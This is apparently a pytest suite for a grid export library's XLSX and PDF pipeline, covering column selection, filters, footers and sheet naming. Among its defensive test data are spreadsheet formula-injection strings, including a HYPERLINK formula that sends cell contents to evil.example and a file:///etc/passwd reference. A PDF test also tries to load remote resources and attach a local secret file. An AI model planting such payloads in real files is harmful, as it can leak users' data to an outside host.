"""GridViewSpec export pipeline tests."""

from __future__ import annotations

import http.server
import io
import re
import threading
from collections.abc import Callable
from dataclasses import replace
from pathlib import Path
from typing import Literal

import pytest
from weasyprint.urls import URLFetcherResponse

from grid_view_spec.export.columns import (
    ResolvedExportTable,
    resolve_export_column_ids,
    resolve_export_table,
)
from grid_view_spec.export.context import ExportContextLike
from grid_view_spec.export.meta import build_export_meta_lines
from grid_view_spec.export.payload import build_export_payload
from grid_view_spec.export.pdf.backends import get_pdf_backend
from grid_view_spec.export.pipeline import render_pdf_html, render_xlsx_report
from grid_view_spec.export.print import grid_table_print_context
from grid_view_spec.export.registry import (
    ExportTableNotFoundError,
    GridViewExportJob,
    PdfExportEntry,
    XlsxExportEntry,
    clear_pdf_exports,
    clear_xlsx_exports,
    get_pdf_export,
    get_xlsx_export,
    register_pdf_export,
    register_xlsx_export,
)
from grid_view_spec.export.xlsx import (
    XlsxCell,
    XlsxMergeRange,
    XlsxReport,
    XlsxSheet,
    render_xlsx_workbook,
)
from grid_view_spec.hosts.export import xlsx_file
from grid_view_spec.hosts.memory import InMemoryHost
from grid_view_spec.search import RowPage
from grid_view_spec.types.export_context import ExportRequestContext
from grid_view_spec.types.filters_v2 import GridViewFilter, GridViewFilters, GridViewFilterState
from grid_view_spec.types.header import GridViewHeader
from grid_view_spec.types.host import GridViewHost
from grid_view_spec.types.json import JsonValue, RowDict
from grid_view_spec.types.layout import GridViewArea, GridViewLayout
from grid_view_spec.types.spec import GridViewSpec
from grid_view_spec.types.table_v2 import (
    GridViewColumn,
    GridViewColumnGroup,
    GridViewTable,
    GridViewTableFooter,
    GridViewTableHeader,
)
from grid_view_spec.types.toolbar import GridViewSearch, GridViewToolbar

pytest.importorskip("jinja2")


PIXEL = (
    "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk"
    "+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
)


def _translation_host() -> InMemoryHost:
    return InMemoryHost(
        translations={
            "export.meta.search": "Search: %(query)s",
            "export.meta.filters": "Filters: %(filters)s",
            "export.meta.filter_part": "%(label)s: %(values)s",
        }
    )


def _export_spec() -> GridViewSpec:
    filters = GridViewFilters(
        id="page_filters",
        schema=(
            GridViewFilter(
                id="period",
                label="Period",
                param="period",
                type="select",
                options=(),
            ),
        ),
        state=GridViewFilterState(),
    )
    return GridViewSpec(
        id="records",
        blocks=(
            GridViewHeader(id="page_header", title="Records"),
            filters,
            GridViewToolbar(
                id="toolbar_records",
                search=GridViewSearch(),
                filters="page_filters",
                target="records",
            ),
            GridViewTable(
                id="records",
                backend="simple",
                columns=(
                    GridViewColumn(id="name", label="Name", field="name"),
                    GridViewColumn(id="amount", label="Amount", field="amount", hidden=True),
                ),
            ),
        ),
        layout=GridViewLayout(
            root=GridViewArea(id="root", blocks=("page_header", "toolbar_records", "records"))
        ),
    )


def _sample_rows() -> tuple[dict[str, int | str], ...]:
    return ({"name": "Alpha", "amount": 1}, {"name": "Beta", "amount": 2})


def _filtered_export_ctx() -> ExportRequestContext:
    return ExportRequestContext(
        query={"export_cols": "name", "q": "Alpha", "period": "2024-01"},
        table_id="records",
    )


def test_pipeline_module_has_no_runtime_xlsx_report_binding() -> None:
    import grid_view_spec.export.pipeline as pipeline_mod

    assert "XlsxReport" not in pipeline_mod.__dict__


def test_django_export_context_delegates_export_context_like() -> None:
    import inspect

    from grid_view_spec.backends.django.export import DjangoExportContext
    from grid_view_spec.export.context import ExportContextLike
    from grid_view_spec.types.export_context import ExportRequestContext

    ctx = ExportRequestContext(
        query={"export_cols": "name", "q": "Alpha"},
        subtitle="Sub",
        table_id="records",
        builder="my_builder",
    )
    pytest.importorskip("django")
    from django.test import RequestFactory

    request = RequestFactory().get("/export/?builder=my_builder&q=Alpha&export_cols=name")
    django_ctx = DjangoExportContext(request=request, _base=ctx)

    assert django_ctx.builder_key() == "my_builder"
    assert django_ctx.search_query() == "Alpha"
    assert django_ctx.export_col_ids() == ("name",)
    assert django_ctx.table_id == "records"
    assert django_ctx.subtitle == "Sub"

    protocol_members = {
        name for name, _value in inspect.getmembers(ExportContextLike) if not name.startswith("_")
    }
    for member in protocol_members:
        assert hasattr(django_ctx, member), f"DjangoExportContext missing {member!r}"

    # ``query`` keeps the first value of a repeated key; the named fields keep the last one.
    repeated = RequestFactory().get("/export/?status=new&status=paid&builder=a&builder=b%20")
    from_request = DjangoExportContext.from_request(repeated, table_id="records")
    assert from_request.query == {"status": "new", "builder": "a"}
    assert (from_request.builder_key(), from_request.table_id) == ("b", "records")
    assert from_request.request.GET.getlist("status") == ["new", "paid"]


@pytest.mark.parametrize(
    ("query", "names"),
    [
        ({"q": "Alpha", "period": "2024-01"}, ("Alpha",)),
        ({"col_q": '{"name": {"values": ["Alpha"], "match": "exact"}}'}, ("Alpha",)),
        ({"col_q": '{"name": {"values": []}}'}, ()),
        ({"q": "2000"}, ()),  # only the hidden column holds it
        ({"col_q": '{"name": "^al"}'}, ("Alpha",)),
        ({"col_q": '{"name": "ta$"}'}, ("Beta",)),
        ({"col_q": '{"name": "!alpha"}'}, ("Beta", "Gamma")),
        ({"col_q": '{"name": "empty"}'}, ()),
        # ``amount`` is hidden and not exported; its filter still selects rows.
        ({"col_q": '{"amount": ">1000"}'}, ("Beta",)),
        ({"col_q": '{"amount": "400..600"}'}, ("Gamma",)),
        ({"col_q": '{"amount": {"mode": "empty"}}'}, ("Alpha",)),
        ({"col_q": '{"amount": {"mode": "non_empty"}}'}, ("Beta", "Gamma")),
        ({"col_q": '{"tags": {"values": ["lab"]}}'}, ("Alpha", "Gamma")),
    ],
)
def test_resolve_export_table_honors_export_cols_and_search(
    query: dict[str, str], names: tuple[str, ...]
) -> None:
    table = GridViewTable(
        id="records",
        backend="simple",
        columns=(
            GridViewColumn(id="name", label="Name", field="name"),
            GridViewColumn(
                id="amount",
                label="Amount",
                field="amount",
                hidden=True,
                filter=GridViewFilter(id="amount", label="Amount", param="amount", type="number"),
            ),
            GridViewColumn(
                id="tags",
                label="Tags",
                field="tags",
                hidden=True,
                filter=GridViewFilter(id="tags", label="Tags", param="tags", type="set"),
            ),
        ),
    )
    spec = GridViewSpec(
        id="records",
        blocks=(table,),
        layout=GridViewLayout(root=GridViewArea(id="root", blocks=("records",))),
    )
    rows: tuple[RowDict, ...] = (
        {"name": "Alpha", "amount": 0, "tags": ["lab"]},
        {"name": "Beta", "amount": 2000, "tags": ["xray"]},
        {"name": "Gamma", "amount": 500, "tags": ["xray", "lab"]},
    )
    ctx = ExportRequestContext(query={"export_cols": "name", **query}, table_id="records")

    resolved = resolve_export_table(spec, rows, ctx)

    assert resolved is not None
    assert [col.id for col in resolved.columns] == ["name"]
    assert tuple(row["name"] for row in resolved.rows) == names


@pytest.mark.parametrize(
    ("query", "page", "names", "footer"),
    [
        ({}, False, ["Beta", "Alpha"], True),
        ({"sort": '[{"colId": "name", "sort": "asc"}]'}, False, ["Alpha", "Beta"], True),
        ({"q": ">"}, False, ["Beta", "Alpha"], True),
        ({"period": "2024-01"}, False, ["Beta", "Alpha"], True),
        ({"q": "beta"}, False, ["Beta"], False),
        ({"col_q": '{"name": "a"}'}, False, ["Beta", "Alpha"], False),
        # the project has searched and summed the rows of a RowPage itself
        ({"q": "gamma"}, True, ["Beta", "Alpha"], True),
    ],
)
def test_an_export_of_a_part_has_no_footer_row_for_all(
    query: dict[str, str], page: bool, names: list[str], footer: bool
) -> None:
    table = GridViewTable(
        id="records",
        columns=(GridViewColumn(id="name", label="Name"), GridViewColumn(id="sum", label="Sum")),
        footer=GridViewTableFooter(label="Total"),
        extra={"footer_row": {"sum": 3}},
    )
    rows: tuple[RowDict, ...] = ({"name": "Beta"}, {"name": "Alpha"})
    job = GridViewExportJob(
        GridViewSpec(id="records", blocks=(table,)), RowPage(rows, total=2) if page else rows
    )
    report, _payload = render_xlsx_report(
        InMemoryHost(), ExportRequestContext(query=query), XlsxExportEntry(lambda _host, _ctx: job)
    )
    sheet = report.sheets[0]
    assert [row[0] for row in sheet.data_rows] == names
    assert bool(sheet.footer_rows) is footer


def test_build_export_meta_lines_from_filters_and_search() -> None:
    spec = _export_spec()
    ctx = ExportRequestContext(query={"q": "Alpha", "period": "2024-01"})
    lines = build_export_meta_lines(spec, ctx, _translation_host())
    assert any("Alpha" in line for line in lines)
    assert any("Period" in line for line in lines)


def test_the_subtitle_of_a_file_names_every_column_filter() -> None:
    spec = _export_spec()
    query = {"col_q": '{"name": {"values": ["Alpha", "Beta"]}, "amount": {"mode": "empty"}}'}
    ctx = ExportRequestContext(query=query)
    table = resolve_export_table(spec, _sample_rows(), ctx)
    text = " ".join(build_export_meta_lines(spec, ctx, _translation_host(), resolved=table))
    assert "Alpha, Beta" in text and "empty" in text


def test_spec_pdf_pipeline_renders_table_rows() -> None:
    spec = _export_spec()
    host = InMemoryHost()
    ctx = _filtered_export_ctx()

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        _ = host
        _ = export_ctx
        return GridViewExportJob(spec=spec, rows=_sample_rows(), table_id="records")

    clear_pdf_exports()
    register_pdf_export("demo", builder)
    html, payload = render_pdf_html(host, ctx, get_pdf_export("demo"))
    assert payload.table is not None
    assert payload.resolved is not None
    assert len(payload.resolved.rows) == 1
    assert "Alpha" in html
    assert "Beta" not in html
    clear_pdf_exports()


def test_spec_xlsx_pipeline_renders_filtered_rows() -> None:
    spec = _export_spec()
    host = _translation_host()
    ctx = _filtered_export_ctx()

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        _ = host
        _ = export_ctx
        return GridViewExportJob(spec=spec, rows=_sample_rows(), table_id="records")

    clear_xlsx_exports()
    register_xlsx_export("demo", builder)
    report, payload = render_xlsx_report(host, ctx, get_xlsx_export("demo"))
    sheet = report.sheets[0]
    assert payload.resolved is not None
    assert [col.id for col in payload.resolved.columns] == ["name"]
    assert sheet.header_rows == (("Name",),)
    assert sheet.data_rows == (("Alpha",),)
    clear_xlsx_exports()


@pytest.mark.parametrize("engine", ["xlsxwriter", "openpyxl"])
def test_xlsx_strings_stay_text_and_other_values_keep_their_type(engine: str) -> None:
    openpyxl = pytest.importorskip("openpyxl")
    pytest.importorskip(engine)
    texts = (
        '=HYPERLINK("http://evil.example/?"&A1,"open")',
        "{=1+1}",
        "http://evil.example",
        "mailto:a@evil.example",
        "internal:Data!A1",
        "external:\\\\evil\\share.xlsx",
        "file:///etc/passwd",
        "#N/A",
        "007",
    )
    typed: tuple[XlsxCell, ...] = (1, 1.5, True)
    sheet = XlsxSheet(
        name="Data",
        title_rows=(("=title",),),
        header_rows=(("=header",),),
        data_rows=(texts, typed),
        footer_rows=(("{=footer}",),),
    )

    payload = render_xlsx_workbook(XlsxReport(sheets=[sheet]), engine=engine)
    worksheet = openpyxl.load_workbook(io.BytesIO(payload))["Data"]
    rows = [[cell for cell in row if cell.value is not None] for row in worksheet.iter_rows()]
    cells = [cell for row in rows for cell in row]

    assert [(cell.value, cell.data_type) for cell in cells] == [
        *((text, "s") for text in ("=title", "=header", *texts)),
        (1, "n"),
        (1.5, "n"),
        (True, "b"),
        ("{=footer}", "s"),
    ]
    assert not any(cell.hyperlink for cell in cells)


@pytest.mark.parametrize("engine", ["xlsxwriter", "openpyxl"])
def test_xlsx_merged_cell_keeps_its_text(engine: str) -> None:
    openpyxl = pytest.importorskip("openpyxl")
    pytest.importorskip(engine)
    sheet = XlsxSheet(
        name="Data",
        header_rows=(("Group", "", "Other"),),
        data_rows=(("a", "b", "c"),),
        merges=[XlsxMergeRange(0, 0, 0, 1)],
    )
    payload = render_xlsx_workbook(XlsxReport(sheets=[sheet]), engine=engine)
    worksheet = openpyxl.load_workbook(io.BytesIO(payload))["Data"]
    assert [str(cells) for cells in worksheet.merged_cells.ranges] == ["A1:B1"]
    assert [[cell.value or None for cell in row] for row in worksheet.iter_rows()] == [
        ["Group", None, "Other"],
        ["a", "b", "c"],
    ]


@pytest.mark.parametrize("engine", ["xlsxwriter", "openpyxl"])
def test_xlsx_exports_any_sheet_name(engine: str) -> None:
    openpyxl = pytest.importorskip("openpyxl")
    pytest.importorskip(engine)
    names = [
        "a[b]:c*d?e/f\\g",
        "'quoted'",
        "",
        "''",
        "x" * 40,
        "X" * 31,
        "x" * 32,
        "звіт",
        "HISTORY",
        "a" + "😀" * 16,
    ]
    report = XlsxReport(sheets=[XlsxSheet(name=name) for name in names])
    workbook = openpyxl.load_workbook(io.BytesIO(render_xlsx_workbook(report, engine=engine)))
    assert workbook.sheetnames == [
        "a_b__c_d_e_f_g",
        "quoted",
        "Sheet1",
        "Sheet1 (2)",
        "x" * 31,
        "X" * 27 + " (2)",
        "x" * 27 + " (3)",
        "звіт",
        "HISTORY (2)",
        "a" + "😀" * 15,
    ]


def test_unknown_engine_is_an_error_that_names_the_known_ones() -> None:
    with pytest.raises(ValueError, match="'chrome'; known engines: weasyprint"):
        get_pdf_backend("chrome")

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        raise AssertionError("the engine is checked before the builder runs")

    with pytest.raises(ValueError, match="'excel'; known engines: xlsxwriter, openpyxl"):
        xlsx_file(InMemoryHost(), ExportRequestContext(), XlsxExportEntry(builder), engine="excel")


def test_pdf_loads_only_data_addresses_and_the_source_of_the_project(tmp_path: Path) -> None:
    seen: list[str] = []

    class Listener(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            seen.append(self.path)
            self.send_error(404)

    (tmp_path / "secret.txt").write_text("secret")
    local = (tmp_path / "secret.txt").as_uri()
    backend = get_pdf_backend()
    with http.server.HTTPServer(("127.0.0.1", 0), Listener) as server:
        threading.Thread(target=server.serve_forever, daemon=True).start()
        site = f"http://127.0.0.1:{server.server_port}"
        html = (
            f"<style>@import '{site}/style.css';</style>"
            f'<link rel="attachment" href="{local}"><img src="{site}/image.png">'
            f'<object data="{site}/object"></object><img src="{PIXEL}">'
        )
        pdf = backend.render_html(html)
        server.shutdown()
    assert seen == []
    assert pdf.startswith(b"%PDF") and b"/EmbeddedFile" not in pdf
    assert b"/Subtype /Image" in pdf

    asked: list[str] = []

    def fetcher(url: str) -> URLFetcherResponse:
        asked.append(url)
        return URLFetcherResponse(url, "from the project", {"Content-Type": "text/plain"})

    pdf = backend.render_html(
        f'<link rel="attachment" href="app:logo"><img src="{PIXEL}">', url_fetcher=fetcher
    )
    assert asked == ["app:logo"]
    assert b"/EmbeddedFile" in pdf and b"/Subtype /Image" in pdf


def test_spec_xlsx_pipeline_replays_filter_meta_lines() -> None:
    spec = _export_spec()
    host = _translation_host()
    ctx = _filtered_export_ctx()

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        _ = host
        _ = export_ctx
        return GridViewExportJob(spec=spec, rows=_sample_rows(), table_id="records")

    clear_xlsx_exports()
    register_xlsx_export("demo", builder)
    report, payload = render_xlsx_report(host, ctx, get_xlsx_export("demo"))
    assert any("Alpha" in line for line in payload.meta_lines)
    assert any("Period" in line for line in payload.meta_lines)
    title_text = " ".join(str(cell) for row in report.sheets[0].title_rows for cell in row)
    assert "Period" in title_text
    clear_xlsx_exports()


@pytest.mark.parametrize(
    ("asked", "with_settings", "without_settings"),
    [
        (("cost", "name"), ("cost", "name"), ("name",)),  # the user made ``cost`` visible
        (("secret", "cost"), ("cost",), ("name",)),
        (("name", "cost", "name"), ("name", "cost"), ("name",)),
        (("other",), ("name",), ("name",)),
        ((), ("name",), ("name",)),
    ],
)
def test_a_file_has_the_columns_that_the_user_sees(
    asked: tuple[str, ...], with_settings: tuple[str, ...], without_settings: tuple[str, ...]
) -> None:
    table = GridViewTable(
        id="records",
        settings=("modal",),
        columns=(
            GridViewColumn(id="name", label="Name"),
            GridViewColumn(id="cost", label="Cost", hidden=True),
            GridViewColumn(id="secret", label="Secret", exportable=False),
        ),
    )
    assert resolve_export_column_ids(table, asked) == with_settings
    assert resolve_export_column_ids(replace(table, settings=None), asked) == without_settings


def test_resolve_export_column_ids_empty_when_no_exportable_columns() -> None:
    table = GridViewTable(
        id="records",
        columns=(
            GridViewColumn(id="name", label="Name", field="name", hidden=True),
            GridViewColumn(id="amount", label="Amount", field="amount", exportable=False),
        ),
    )
    assert resolve_export_column_ids(table, None) == ()
    assert resolve_export_column_ids(table, ("name", "amount")) == ()


def test_print_context_builds_grouped_header_rows() -> None:
    table = GridViewTable(
        id="records",
        columns=(
            GridViewColumn(id="a", label="A", field="a"),
            GridViewColumn(id="b", label="B", field="b"),
        ),
        header=GridViewTableHeader(
            groups=(GridViewColumnGroup(id="g1", label="Group", columns=("a", "b")),),
            groups_order=("g1",),
        ),
    )
    resolved = ResolvedExportTable(
        table=table,
        columns=table.columns,
        rows=({"a": "1", "b": "2"},),
    )
    print_ctx = grid_table_print_context(resolved)
    assert len(print_ctx["header_rows"]) == 2
    assert print_ctx["header_rows"][0][0]["label"] == "Group"
    assert print_ctx["header_rows"][0][0]["colspan"] == 2
    assert print_ctx["header_rows"][1][0]["label"] == "A"


def test_print_context_keeps_raw_values_and_marks_empty_cells() -> None:
    values: list[JsonValue] = ["2024-05-03T01:30:00+03:00", "1,234", None, " ", "\u2013", []]
    column = GridViewColumn(id="a", label="A", type="datetime")
    table = GridViewTable(id="records", columns=(column,))
    resolved = ResolvedExportTable(
        table=table, columns=table.columns, rows=tuple({"a": value} for value in values)
    )
    rows = grid_table_print_context(resolved)["rows"]
    assert [row["cells"] for row in rows] == [
        ["2024-05-03T01:30:00+03:00"],
        ["1,234"],
        *[["—"]] * 4,
    ]


@pytest.mark.parametrize("backend", ["ag_grid", "simple"])
def test_export_without_a_printable_table_never_shows_raw_rows(
    backend: Literal["ag_grid", "simple"],
) -> None:
    columns = (
        GridViewColumn(id="open", label="Open", field="open"),
        GridViewColumn(id="hidden", label="Hidden", field="hidden", hidden=True),
        GridViewColumn(id="closed", label="Closed", field="closed", exportable=False),
    )
    spec = GridViewSpec(id="p", blocks=(GridViewTable(id="t", backend=backend, columns=columns),))
    row: RowDict = {key: f"raw-{key}" for key in ("open", "hidden", "closed", "unnamed", "__k__")}
    host, ctx = InMemoryHost(), ExportRequestContext()

    def job(table_id: str) -> Callable[[GridViewHost, ExportContextLike], GridViewExportJob]:
        return lambda _host, _ctx: GridViewExportJob(
            spec, (row,), table_id=table_id, chart_images=("chart",)
        )

    with pytest.raises(ExportTableNotFoundError, match="no simple table 'typo'"):
        render_pdf_html(host, ctx, PdfExportEntry(job("typo")))
    with pytest.raises(ExportTableNotFoundError, match="no simple table 'typo'"):
        render_xlsx_report(host, ctx, XlsxExportEntry(job("typo")))

    html, _ = render_pdf_html(host, ctx, PdfExportEntry(job("")))
    assert re.findall(r"raw-\w+", html) == (["raw-open"] if backend == "simple" else [])
    assert "base64,chart" in html
    if backend == "ag_grid":
        with pytest.raises(ExportTableNotFoundError, match="resolved simple table block"):
            render_xlsx_report(host, ctx, XlsxExportEntry(job("")))
        # A report without the rows of the page would look complete.
        with pytest.raises(ExportTableNotFoundError, match="rows but no simple table"):
            render_pdf_html(
                host, ctx, PdfExportEntry(lambda _host, _ctx: GridViewExportJob(spec, (row,)))
            )


def test_build_export_payload_resolves_simple_table_block() -> None:
    spec = _export_spec()
    host = InMemoryHost()
    ctx = ExportRequestContext(table_id="records")
    payload = build_export_payload(spec, ({"name": "Alpha"},), ctx, host=host)
    assert payload.resolved is not None
    assert payload.table is not None
    assert payload.title == "Records"
